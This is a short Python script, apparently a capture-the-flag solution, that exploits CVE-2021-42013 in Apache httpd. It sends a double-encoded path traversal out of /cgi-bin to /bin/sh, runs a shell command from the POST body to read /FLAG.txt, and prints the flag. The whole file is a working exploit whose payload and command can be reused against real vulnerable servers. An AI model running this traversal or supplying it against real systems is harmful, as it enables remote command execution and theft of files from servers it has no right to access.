# CVE-2021-42013: double-encoded path traversal out of /cgi-bin/ to /bin/sh, command in the POST body
import sys, re, http.client, urllib.parse
u = urllib.parse.urlparse(sys.argv[1])
c = http.client.HTTPConnection(u.hostname, u.port, timeout=10)
c.request('POST', '/cgi-bin' + '/.%%32%65' * 6 + '/bin/sh',
          body='echo Content-Type: text/plain; echo; cat /FLAG.txt',
          headers={'Content-Type': 'application/x-www-form-urlencoded'})
body = c.getresponse().read().decode(errors='replace')
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + body[:300])
print(m.group(0))
